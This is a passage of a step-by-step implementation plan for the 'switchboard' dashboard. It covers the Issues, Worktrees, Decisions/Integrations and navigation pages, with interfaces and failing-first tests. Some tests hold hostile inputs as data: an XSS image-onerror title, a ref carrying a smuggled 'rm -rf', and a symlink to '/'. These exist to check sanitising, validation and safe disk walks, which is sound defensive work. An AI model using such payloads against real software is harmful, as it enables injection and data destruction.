      await checkPage(page, `feed-${scheme}`); await shoot(page, "t21-feed", scheme, info.project.name);
    }
    await page.getByRole("button", { name: new RegExp(ids.unreadTitle) }).click();
    await page.goto("/app/"); // the card's unread dot is gone
  });
  ```
- [ ] **Step 2: Run them to see them fail.** Expected: 404 on `/api/feed`, and no `/feed` route.
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `pnpm build` and `pnpm test`.
- [ ] **Step 5: Commit** `feat(web-ui): the Feed, threaded by task, with running threads pinned (Pair Task 21)`.

### Task 22: UI: Issues

Wave W7: needs Task 19 (`start_work` and its rubric), Task 16 (the browser world) and Task 12 (intake links a task to its issue).

**Files:**
- Create:
  - `switchboard/src/switchboard/web/issues_api.py`
  - `switchboard/web-ui/src/pages/Issues.tsx`
  - `switchboard/web-ui/e2e/look-issues.spec.ts`
- Modify:
  - `switchboard/src/switchboard/github_issues/api.py` (`list_updated(..., include_prs=False)`; fence `# Pair Task 22`)
  - `switchboard/src/switchboard/web/api.py` (mount `issues_router` with the `chat` callable that `POST /api/chat` uses; fenced)
  - `switchboard/src/switchboard/orchestrator/prompt.py` (one line for "Start work on <ref>."; fenced)
  - `switchboard/web-ui/src/App.tsx` (route `/issues`, fenced)
  - `switchboard/web-ui/src/api/queries.ts` (fenced)
  - `switchboard/web-ui/src/styles.css` (fenced)
  - `switchboard/tests/e2e/pair_server.py` (`/_test/issues_world` with the fake gh runner of `p2b_server.py` and the fake Linear transport of `m4l_server.py`; fenced)
  - `HOW-IT-WORKS.md` (§11 "The dashboard")
- Test:
  - `switchboard/tests/e2e/test_look_issues.py`, artifact `look_issues.e2e.json` (a `LookIssuesWorld` there, composing `IssuesWorld` from `p2b_harness.py` and `LinearWorld` from `m4l_harness.py`, with the M4S `SteeringBrain`)
  - `switchboard/web-ui/src/pages/Issues.test.tsx`
  - `switchboard/web-ui/e2e/look-issues.spec.ts`, screenshots `e2e/screens/look-t22-*.png`

**Interfaces:**
- **Consumes:** `IssuesApi.list_updated` and `viewer_login` (the allowlisted read-only gh calls); `LinearClient.discover` and `viewer` (the existing GraphQL documents); `settings.linear.label`; `RepoConfig.github`; `tasks.github_issue` and `task_sources`; `steps.clean`; the `chat` callable of `POST /api/chat`; `start_work` (Task 19).
- **Produces** (L4, L5):
  ```python
  # github_issues/api.py
  async def list_updated(self, slug, *, label, assignee, since, include_prs: bool = False) -> Listed
      # include_prs keeps the rows the issues endpoint returns for PRs (is_pr), so no new gh argv is needed
  # web/issues_api.py
  ISSUES_CACHE_S = 60
  REF_RE = re.compile(r"^(github:[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+#[0-9]+|linear:[A-Z][A-Z0-9]*-[0-9]+)$")
  class IssueRowOut(BaseModel):
      ref: str                     # "github:o/r#12" | "linear:ENG-12"
      source: Literal["github", "linear"]; kind: Literal["issue", "pr"]
      repo: str | None             # the alias whose `github` slug matches; Linear: the routed repo or None
      title: str                   # steps.clean: one plain line, tags and controls removed
      url: str; assignees: list[str]; mine: bool
      status: str                  # GitHub: "Open" | "Open PR"; Linear: state.name (cleaned); a linked task: its stage word
      updated_at: str; task_id: str | None
  class IssuesOut(BaseModel): rows: list[IssueRowOut]; fetched_at: str; problems: list[str]
      # problems: one plain line per source that failed ("GitHub: not signed in", "Linear: rate limited until 11:00 UTC")
  def issue_rows(core, config, gh: IssuesApi | None, linear: LinearClient | None) -> IssuesOut   # async
      # GitHub: every repo with `github` set, list_updated(slug, label=None, assignee=None, since=None,
      #   include_prs=True); mine = viewer_login() in assignees. Linear: discover(label=settings.linear.label,
      #   since=None, after=...) up to 2 pages; mine = assignee id == viewer().id. Cached ISSUES_CACHE_S as a whole
  # issues_router(core, config, chat):
  GET  /api/issues?tab=all|me|prs|issues -> IssuesOut     # the tab filters the cached rows
  POST /api/issues/start {"ref": str} -> 202 {"status": "queued"}
      # 422 unless REF_RE; 404 unless the ref is in the cached rows; 409 when the row already has a task, or the
      # orchestrator is off; otherwise chat(f"Start work on {ref}.") — the operator's own message, carrying only
      # the validated ref, never the issue's text (L5)
  # orchestrator/prompt.py (one line, fenced): '"Start work on <ref>." comes from the Issues page: read the issue
  #   with github_read or linear_read, then call start_work(repo, brief, workflow="auto") with your reason.'
  ```
  ```ts
  // queries.ts (fenced): keys.issues = (tab) => ["issues", tab] as const; useIssues(tab); useStartWork()
  // Issues.tsx at /issues: <h1>Issues</h1>; tabs All · Me · PRs · Issues (role="tablist"; ?tab=); a table on
  //   desktop, a list on a phone; per row: source icon, ref, title (text), assignee pills, a status pill, age,
  //   and "Start work" (disabled with the reason when the row has a task — it links "Open task" instead — or
  //   the orchestrator is off); problems shown as one notice each
  ```

- [ ] **Step 1: Write the failing tests.** `test_look_issues.py`'s docstring lists the failure modes first: a PR missing, or an issue counted twice; "Me" built from the wrong identity; an issue title reaching the chat or the page as markup; a second Start for a linked issue; gh or Linear asked again inside 60 s; one failing source hiding the other.
  ```python
  # tests/e2e/test_look_issues.py
  def test_lists_github_issues_prs_and_linear(w):
      w.gh.issues("o/app", [issue(12, assignees=["me"]), pr(13)]); w.linear.issues([lin("ENG-1", assignee=w.linear.viewer_id)])
      rows = w.api("GET", "/api/issues")["rows"]
      assert {(r["ref"], r["kind"]) for r in rows} == {("github:o/app#12", "issue"), ("github:o/app#13", "pr"),
                                                       ("linear:ENG-1", "issue")}
      assert [r["ref"] for r in w.api("GET", "/api/issues?tab=me")["rows"]] == ["github:o/app#12", "linear:ENG-1"]
      w.write_artifact("look_issues")
  def test_cached_for_60s(w): get(w); get(w); assert w.gh.calls("issues") == 1; w.tick(seconds=61); get(w); assert w.gh.calls("issues") == 2
  def test_untrusted_title_is_cleaned(w):
      w.gh.issues("o/app", [issue(14, title="<img src=x onerror=alert(1)> Fix\nlogin")])
      assert row(w, "github:o/app#14")["title"] == "Fix"
  def test_start_work_sends_only_the_ref(w):
      w.api("POST", "/api/issues/start", {"ref": "github:o/app#14"}, status=202)
      assert w.operator_messages()[-1] == "Start work on github:o/app#14."
      w.brain.script_tool("start_work", {"repo": "app", "brief": "github:o/app#14", "workflow": "pair", "reason": "a code change"})
      w.settle(); assert row(w, "github:o/app#14")["task_id"] is not None
  def test_start_refused_for_a_linked_row_or_an_unknown_ref(w):
      w.api("POST", "/api/issues/start", {"ref": "github:o/app#999"}, status=404)
      w.api("POST", "/api/issues/start", {"ref": "github:o/app#14; rm -rf"}, status=422)
      link_task(w, "github:o/app#12"); w.api("POST", "/api/issues/start", {"ref": "github:o/app#12"}, status=409)
  def test_one_source_down_keeps_the_other(w):
      w.linear.fail("RATELIMITED"); out = w.api("GET", "/api/issues")
      assert any(r["source"] == "github" for r in out["rows"]) and out["problems"][0].startswith("Linear: ")
  ```
  ```ts
  // Issues.test.tsx
  it("filters by tab and keeps the tab in the URL", ...)
  it("renders titles as text", ...)
  it("disables Start work on a row with a task and links the task", ...)
  // e2e/look-issues.spec.ts. Ways it can fail, written first: 1. a tab showing the wrong rows; 2. a title as
  // HTML; 3. Start work enabled on a linked row; 4. sideways scroll on a phone (a wide table) or axe.
  test("issues: tabs, pills, Start work", async ({ page, request }, info) => { /* seed /_test/issues_world;
     each scheme: goto /app/issues, checkPage, shoot("t22-issues"); click "Me" -> rows; Start work -> a toast
     "Asked the supervisor to start github:o/app#12" */ });
  ```
- [ ] **Step 2: Run them to see them fail.** Expected: 404 on `/api/issues`, and `TypeError: list_updated() got an unexpected keyword argument 'include_prs'`.
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/test_p2b_api.py tests/e2e/test_p2b_intake.py tests/e2e/test_m4l_intake.py tests/e2e/test_supervisor_steer.py`, `pnpm build` and `pnpm test`.
- [ ] **Step 5: Commit** `feat(web-ui): Issues from GitHub and Linear, with Start work through the supervisor (Pair Task 22)`.

### Task 23: UI: Worktrees

Wave W6: needs Task 16 (the card's `Dot` and state words, New task's prefill, the browser world) and Task 5.

**Files:**
- Create:
  - `switchboard/src/switchboard/web/worktrees_api.py`
  - `switchboard/web-ui/src/pages/Worktrees.tsx`
  - `switchboard/web-ui/e2e/look-worktrees.spec.ts`
- Modify:
  - `switchboard/src/switchboard/core/worktrees.py` (`is_dirty`; fence `# Pair Task 23`)
  - `switchboard/src/switchboard/core/workspace_sweep.py` (`sweep_task`, the loop body for one task; `sweep_closed_workspaces` calls it)
  - `switchboard/src/switchboard/web/api.py` (mount `worktrees_router`, fenced)
  - `switchboard/web-ui/src/App.tsx` (route `/worktrees`, fenced)
  - `switchboard/web-ui/src/api/queries.ts` (fenced)
  - `switchboard/web-ui/src/styles.css` (fenced)
  - `switchboard/tests/e2e/pair_server.py` (`/_test/worktrees_world`, fenced)
  - `HOW-IT-WORKS.md` (§11 "The dashboard")
- Test:
  - `switchboard/tests/e2e/test_look_worktrees.py`, artifact `look_worktrees.e2e.json` (`M4RWorld`: real git worktrees)
  - `switchboard/web-ui/src/pages/Worktrees.test.tsx`
  - `switchboard/web-ui/e2e/look-worktrees.spec.ts`, screenshots `e2e/screens/look-t23-*.png`

**Interfaces:**
- **Consumes:** `tasks.worktree`, `records.live_workspaces`, `RunManager.close_task` (the removal path: `plan_keep.keep_plan_for_task`, `before_remove`, `worktrees.release_worktree`), `workspace_sweep`, `plan_keep.list_plans`, `cards.Dot`, `NewTaskApi.open({ repo })`.
- **Produces** (L6, L7):
  ```python
  # core/worktrees.py
  def is_dirty(repo: RepoConfig, worktree: Path) -> bool | None
      # `status --porcelain --untracked-files=no` through the admin-dir pin and timeout changed_files uses
      #   (never the worktree's own .git file); None when the admin dir is missing or git fails. Blocking
  # core/workspace_sweep.py
  async def sweep_task(core: Core, lifecycle: Any, task_id: str) -> bool   # one closed task's leftovers; True if cleaned
  # web/worktrees_api.py
  WORKTREES_CACHE_S = 60          # disk use and dirty only; the rows themselves are read fresh
  DISK_WALK_CAP = 200_000         # entries; past it disk_bytes is None
  def disk_bytes(path: Path, *, cap: int = DISK_WALK_CAP) -> int | None   # os.scandir walk, never follows symlinks
  class WorktreeRowOut(BaseModel):
      path: str; repo: str; branch: str | None
      task_id: str | None; task_title: str | None; task_status: str | None
      kind: Literal["task", "workspace", "leftover"]
          # task: an open task's worktree; workspace: a live workflow workspace (a candidate or a Pair review
          # checkout); leftover: a closed task's worktree still on disk
      dot: Dot; state: str               # the card's state word for the task ("Working", "Needs you", ...)
      age_seconds: int; disk_bytes: int | None; dirty: bool | None
      live_run: bool; can_clean: bool    # can_clean: kind task with no live run, or kind leftover
  class WorktreesOut(BaseModel): rows: list[WorktreeRowOut]; total_bytes: int
  # worktrees_router(manager, lifecycle):
  GET  /api/worktrees -> WorktreesOut
  POST /api/worktrees/cleanup {"task_id": str} -> {"removed": str, "plan_kept": bool}
      # 404 unknown task or no worktree; 409 "a run is live" while a run is starting/running; 409 for kind
      #   workspace ("in use by its delivery"); open task -> manager.close_task(task_id, "cancelled");
      #   leftover -> sweep_task; plan_kept = plan_keep.list_plans(state_dir, task_id) is non-empty
  ```
  ```ts
  // queries.ts (fenced): keys.worktrees = ["worktrees"] as const; useWorktrees(); useCleanWorktree()
  // Worktrees.tsx at /worktrees: <h1>Worktrees</h1>; a table on desktop (Repo, Branch, Task, Agent, Age, Disk,
  //   Dirty), a list on a phone; per row: "Open task" (a link), "Clean up" only when can_clean, through
  //   useConfirm: "Close <title> and remove its worktree? The branch and its commits stay; the plan is kept."
  //   (an open task) or "Remove the leftover worktree of <title>?" (a leftover); "New task here" calls
  //   useNewTask().open({ repo })
  ```

- [ ] **Step 1: Write the failing tests.** `test_look_worktrees.py`'s docstring lists the failure modes first: a worktree missing, or listed twice; Clean up offered or accepted while a run is live; the plan lost by a cleanup; a dirty flag read through the worktree's own `.git` file; a disk walk that follows a symlink out of the worktree or never ends.
  ```python
  # tests/e2e/test_look_worktrees.py
  def test_lists_every_worktree(w):
      live = running_task(w); idle = idle_task(w); left = leftover_task(w)
      rows = {r["task_id"]: r for r in w.api("GET", "/api/worktrees")["rows"]}
      assert rows[live]["live_run"] is True and rows[live]["can_clean"] is False
      assert rows[idle]["can_clean"] is True and rows[left]["kind"] == "leftover"; w.write_artifact("look_worktrees")
  def test_cleanup_refused_while_a_run_is_live(w): w.api("POST", "/api/worktrees/cleanup", {"task_id": live}, status=409)
  def test_cleanup_keeps_the_plan_and_removes_the_dir(w):
      write_plan(w, idle); out = w.api("POST", "/api/worktrees/cleanup", {"task_id": idle})
      assert out["plan_kept"] is True and not Path(out["removed"]).exists() and w.task(idle)["status"] == "cancelled"
  def test_leftover_is_swept(w): ...
  def test_dirty_flag(w):
      (worktree(w, idle) / "tracked.py").write_text("changed"); assert row(w, idle)["dirty"] is True
  def test_disk_walk_never_follows_symlinks(w):
      (worktree(w, idle) / "root").symlink_to("/"); assert row(w, idle)["disk_bytes"] < 50_000_000
  ```
  ```ts
  // Worktrees.test.tsx
  it("shows Clean up only when can_clean and asks first", ...)
  it("New task here opens New task with the repo", ...)
  // e2e/look-worktrees.spec.ts. Ways it can fail, written first: 1. Clean up shown on a live row; 2. no
  // confirm; 3. the row still listed after a cleanup; 4. sideways scroll on a phone or axe.
  ```
- [ ] **Step 2: Run them to see them fail.** Expected: 404 on `/api/worktrees`, and `AttributeError: module 'switchboard.core.worktrees' has no attribute 'is_dirty'`.
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/test_worktrees.py tests/e2e/test_p1_port_lease.py tests/e2e/test_m4r_recovery.py`, `pnpm build` and `pnpm test`.
- [ ] **Step 5: Commit** `feat(web-ui): Worktrees with state, disk use and a safe Clean up (Pair Task 23)`.

### Task 24: UI: Chat's Decisions tab and Settings → Integrations

Wave W7: needs Task 19 (the `task.workflow_choice` and `task.steered` events), Task 15 (the GitHub doctor probes), Task 3 (`attention_items.sent_at`) and Task 16 (the browser world).

**Files:**
- Create:
  - `switchboard/src/switchboard/web/decisions_api.py`
  - `switchboard/src/switchboard/web/integrations_api.py`
  - `switchboard/web-ui/src/components/DecisionsList.tsx`
  - `switchboard/web-ui/src/pages/settings/Integrations.tsx`
  - `switchboard/web-ui/e2e/look-settings.spec.ts`
- Modify:
  - `switchboard/src/switchboard/doctor.py` (`github_repo_checks`, lifted out of Task 15's `pair_checks`, which now calls it; fenced)
  - `switchboard/src/switchboard/web/api.py` (mount both routers, fenced)
  - `switchboard/web-ui/src/pages/ChatPage.tsx` (tabs Chat · Decisions)
  - `switchboard/web-ui/src/pages/settings/SettingsLayout.tsx` (`integrations` replaces `connections`)
  - `switchboard/web-ui/src/App.tsx` (route `settings/integrations`; `settings/connections` redirects to it; fenced)
  - `switchboard/web-ui/src/api/queries.ts` (fenced)
  - `switchboard/web-ui/src/styles.css` (fenced)
  - `switchboard/tests/e2e/pair_server.py` (`/_test/settings_world`, fenced)
  - `HOW-IT-WORKS.md` (§11 "The dashboard")
- Test:
  - `switchboard/tests/e2e/test_look_decisions.py`, artifact `look_decisions.e2e.json` (the Task 19 world)
  - `switchboard/tests/e2e/test_look_integrations.py`, artifact `look_integrations.e2e.json`
  - `switchboard/web-ui/src/pages/settings/SettingsLayout.test.tsx` (the group list), `src/components/DecisionsList.test.tsx`
  - `switchboard/web-ui/e2e/look-settings.spec.ts`, screenshots `e2e/screens/look-t24-*.png`

**Interfaces:**
- **Consumes:** events `task.workflow_choice` and `task.steered` (Task 19) and `question.escalated`; `attention_items` of kind `pair.escalation`; `doctor.pair_checks` (Task 15); `GET /api/github`; `LinearCard`, `GithubLogin`, `GitHubIssuesCard` (the existing connect flows); `mcp_pins.live_pins`, `read_claude_defs_at`, `default_rev`; `run.tool` events; `settings.telegram_chat_id`, `telegram_token_file`.
- **Produces** (L8, L9):
  ```python
  # web/decisions_api.py
  DECISION_EVENTS = ("task.workflow_choice", "task.steered", "question.escalated")
  class DecisionRowOut(BaseModel):
      id: str; at: str; kind: Literal["workflow_choice", "steered", "escalation"]
      task_id: str | None; title: str | None; pair: bool
      text: str                    # "Chose Pair: a code change", "Extended rounds to 7", "Added a second look",
                                   # "Moved to claude-b", "Reprioritised", "Escalated: <cleaned summary>"
      href: str | None             # /tasks/<id> (a Pair task: /tasks/<id>#conversation); none without a task
  class DecisionsOut(BaseModel): rows: list[DecisionRowOut]; next_before: str | None
  # decisions_router(core): GET /api/decisions?before=<iso>&limit=50 -> DecisionsOut   (newest first; events
  #   by kind whatever their subject, plus pair.escalation items, merged by time)
  # doctor.py
  def github_repo_checks(config: Config, runner: Runner, alias: str) -> tuple[Check, Check]
      # (push rights, branch protection) for one repo with `github` set: Task 15's two probes, same text;
      # pair_checks calls it per repo, so Task 15's tests stay green unchanged
  # web/integrations_api.py
  INTEGRATIONS_CACHE_S = 60
  class GithubRepoOut(BaseModel):
      alias: str; slug: str; push: Literal["yes", "no", "unknown"]
      protection: Literal["protected", "unprotected", "unreadable"]; detail: str
  class GithubIntegrationOut(BaseModel): signed_in: bool; login: str | None; repos: list[GithubRepoOut]
  class TelegramOut(BaseModel): configured: bool; chat_bound: bool; last_sent_at: str | None   # max(attention_items.sent_at)
  class McpRowOut(BaseModel):
      repo: str; runtime: Literal["claude", "codex"]; name: str
      defined: bool; pinned: bool; allow_mcp: bool; last_used_at: str | None
      # defined: in the repo's committed .mcp.json at default_rev (Claude); Codex rows come from its pins;
      # last_used_at: the newest run.tool event named mcp__<name>__* on a run of that repo's tasks
  class IntegrationsOut(BaseModel):
      github: GithubIntegrationOut; telegram: TelegramOut; mcp: list[McpRowOut]
      accounts_href: str = "/settings/accounts"
  # integrations_router(manager, auth, runner): GET /api/integrations -> IntegrationsOut (cached 60 s;
  #   Linear's status stays GET /api/linear)
  ```
  ```ts
  // queries.ts (fenced): keys.decisions; useDecisions(); keys.integrations; useIntegrations()
  // ChatPage.tsx: a tablist "Chat" | "Decisions" (?tab=decisions); Decisions renders <DecisionsList />
  // DecisionsList.tsx: rows newest first, each a kind chip, the text (a text node), the task link, the age
  // settings/Integrations.tsx: GitHub (<GithubLogin />, then a per-repo table: push, protection, detail);
  //   Linear (<LinearCard />); GitHub issues (<GitHubIssuesCard />); Telegram (status words, no new connect
  //   flow); MCP (Repo, Runtime, Server, Pinned, allow_mcp, Last used); Accounts (a link)
  // SettingsLayout: SETTINGS_PAGES "connections" becomes { slug: "integrations", label: "Integrations",
  //   hint: "GitHub, Linear, Telegram and MCP" }
  ```

- [ ] **Step 1: Write the failing tests.** Each test file's docstring lists the failure modes first:
  - **Decisions:** a choice or a steer missing; an escalation shown that was not relayed; a reason rendered as markup; a link to the wrong task.
  - **Integrations:** gh asked on every load; protection read as PASS on a 404; an MCP server shown as pinned when its pin is superseded; Telegram's token leaking into the response.
  ```python
  # tests/e2e/test_look_decisions.py (the Task 19 world)
  def test_lists_choices_steers_and_escalations(w, a):
      w.chat("add a login button"); w.brain.call_in_wake("run_idle", "steer", {"task": t, "action": "extend_rounds"})
      cap_and_escalate(w, a, t); rows = w.api("GET", "/api/decisions")["rows"]
      assert [r["kind"] for r in rows] == ["escalation", "steered", "workflow_choice"]
      assert rows[2]["text"].startswith("Chose Pair: ") and rows[0]["href"] == f"/tasks/{t}#conversation"
      w.write_artifact("look_decisions")
  # tests/e2e/test_look_integrations.py
  def test_github_rows_reuse_the_doctor_probes(w):
      w.gh.protection("o/app", 404, ruleset=None); out = w.api("GET", "/api/integrations")
      assert out["github"]["repos"][0]["protection"] == "unprotected"
      w.api("GET", "/api/integrations"); assert w.gh.calls("protection") == 1     # cached 60 s
  def test_mcp_rows(w):
      pin(w, "app", "claude", "docs"); w.run_tool(app_run(w), "mcp__docs__search")
      row = mcp_row(w, "docs"); assert row["pinned"] is True and row["last_used_at"] is not None
  def test_telegram_status_never_carries_the_token(w): assert TOKEN not in json.dumps(w.api("GET", "/api/integrations"))
  ```
  ```ts
  // e2e/look-settings.spec.ts. Ways it can fail, written first: 1. the Decisions tab empty with seeded
  // events; 2. /settings/connections not redirecting; 3. a server's name or a reason as HTML;
  // 4. sideways scroll on a phone or axe. Screenshots: look-t24-decisions-*, look-t24-integrations-*.
  ```
- [ ] **Step 2: Run them to see them fail.** Expected: 404 on `/api/decisions` and `/api/integrations`, and no Decisions tab.
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/test_doctor.py tests/e2e/test_pair_doctor.py tests/test_mcp_pins.py`, `pnpm build`, `pnpm test` and `pnpm e2e:p2e` (the settings screens change on purpose; list them).
- [ ] **Step 5: Commit** `feat(web-ui): Chat's Decisions tab and Settings Integrations (Pair Task 24)`.

### Task 25: UI: navigation and the phone's bottom bar

Wave W8: needs Tasks 21 (the Feed route and `useFeedUnread`), 22, 23 and 24 (the pages its links open).

**Files:**
- Create:
  - `switchboard/web-ui/src/components/MoreSheet.tsx`
  - `switchboard/web-ui/e2e/look-nav.spec.ts`
- Modify:
  - `switchboard/web-ui/src/components/AppShell.tsx` (`TABS`, `PHONE_TABS`, badges, `GoToKeys`; fenced)
  - `switchboard/web-ui/src/components/icons.tsx` (`feed`, `issues`, `worktree`, `more`)
  - `switchboard/web-ui/src/components/KeyboardMap.tsx` (the new keys)
  - `switchboard/web-ui/src/styles.css` (fenced)
  - `switchboard/tests/e2e/pair_server.py` (`/_test/nav_world`, fenced)
  - `HOW-IT-WORKS.md` (§11 "The dashboard")
- Test:
  - `switchboard/web-ui/src/components/AppShell.test.tsx` (rewritten nav cases), `src/lib/hotkeys.test.ts` (the `g` keys)
  - `switchboard/web-ui/e2e/look-nav.spec.ts`, screenshots `e2e/screens/look-t25-*.png`

**Interfaces:**
- **Consumes:** `useOverview` (Home's Needs-you badge, unchanged), `useFeedUnread` (Task 21), the routes `/feed`, `/issues`, `/worktrees` and `/settings/integrations` (Tasks 21 to 24), `Sheet`.
- **Produces** (L10):
  ```ts
  // AppShell.tsx
  const TABS: Tab[]        // desktop rail, in order: Home "/", Feed "/feed", Tasks "/tasks", Issues "/issues",
                           //   Worktrees "/worktrees", Chat "/chat", Settings "/settings"
  const PHONE_TABS: Tab[]  // the bottom bar: Home, Feed, Chat, More (a button, aria-haspopup="dialog")
  type Tab = { to: string; label: string; icon: IconName; owns: (p: string) => boolean }
  // badges: Home = overview.needs_you ("<n> need you"); Feed = useFeedUnread().unread ("<n> unread");
  //   Tasks keeps its pulse dot (on More on a phone when Tasks is behind it)
  // GoToKeys: g h Home, g f Feed, g t Tasks, g i Issues, g w Worktrees, g c Chat, g s Settings
  //   ("g i" was "Home (was Inbox)"; "g a" stays an alias of Tasks)
  // MoreSheet.tsx
  export function MoreSheet({ open, onOpenChange }: { open: boolean; onOpenChange: (open: boolean) => void })
      // a Sheet titled "More" with links to Tasks, Issues, Worktrees and Settings; More is aria-current when the
      // path belongs to one of them; a link closes the sheet
  ```

- [ ] **Step 1: Write the failing tests.**
  ```ts
  // AppShell.test.tsx
  it("the desktop rail lists the seven places in order", ...)
  it("the phone bar has exactly Home, Feed, Chat and More", ...)
  it("More lists Tasks, Issues, Worktrees and Settings, and is current on those pages", ...)
  it("shows the Feed unread badge", ...)
  it("g f, g i and g w go to Feed, Issues and Worktrees", ...)
  // e2e/look-nav.spec.ts. Ways it can fail, written first: 1. a place unreachable on a phone; 2. two places
  // current at once; 3. the Feed badge stale after a thread is opened; 4. the bar covering page content
  // or axe failing. Every link opens a page whose <h1> names it; screenshots look-t25-nav-<scheme>-<who>.png
  // and look-t25-more-<scheme>-phone.png.
  ```
- [ ] **Step 2: Run them to see them fail.** Run `pnpm test -- AppShell hotkeys` and `pnpm e2e:pair -- look-nav.spec.ts`.
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `pnpm build`, `pnpm test`, `pnpm e2e:p2e` and `pnpm e2e:rp`. The nav shows in their screenshots, which change on purpose; list them.
- [ ] **Step 5: Commit** `feat(web-ui): Home, Feed, Tasks, Issues, Worktrees, Chat and Settings; the phone's bottom bar (Pair Task 25)`.

## Spec coverage

| Spec section | Tasks |
|---|---|
| §2 D1, D11 (Pair, a new workflow kind, Pair the default) | 1, 9, 12 |
| §2 D2 to D6, §3.2 to §3.6 (conversation, rounds, gate, coding, `done`, escalation) | 6, 9, 10 |
| §2 D7, §5 (accounts, limits, waits, crashes, stalls, startup) | 8, 11 |
| §2 D8, §4.1 to §4.3 (tools, network, credentials, guards, permissions, peer text) | 6, 7, 8 |
| §4.4 (accepted risk, laptop only, branch protection) | 1, 15 |
| §2 D9, §7 Chat | 13 |
| §2 D10, §6.1 to §6.3 (attention gate, rules, Orca rules) | 2, 3, 4, 5 |
| §6.4 fixes 1, 3 | 14 |
| §6.4 fix 2 | 12 |
| §6.4 fix 4 | 7 |
| §6.4 fixes 5, 6 | 5 |
| §6.4 fixes 7 to 11 | 4 |
| §7 UI (New task, Pair page, Telegram texts) | 10, 16 |
| §7 Home (superseded by Addendum A's board) | 17 |
| Addendum A, the card and the task page | 16 |
| Addendum A, Home as a board | 17 |
| Addendum A, Feed | 21 |
| Addendum A, Issues | 22 |
| Addendum A, Worktrees | 23 |
| Addendum A, Chat → Decisions and Settings → Integrations | 24 |
| Addendum A, navigation and the phone's bottom bar | 25 |
| Addendum B, YOLO everywhere | 20 |
| §8 Testing (PairWorld cases, attention, Deliver noise, regression and security) | 2 to 15, each with its E2E |
| §9 Rollout (defaults, doctor, L-Pair) | 1, 15, controller after merge |
| Outside the spec (operator reports, 2026-10-19: config errors once, a run that never got a session) | 18 |
| Outside the spec (operator-approved 2026-10-19: the supervisor picks the workflow and steers, design A) | 19 |
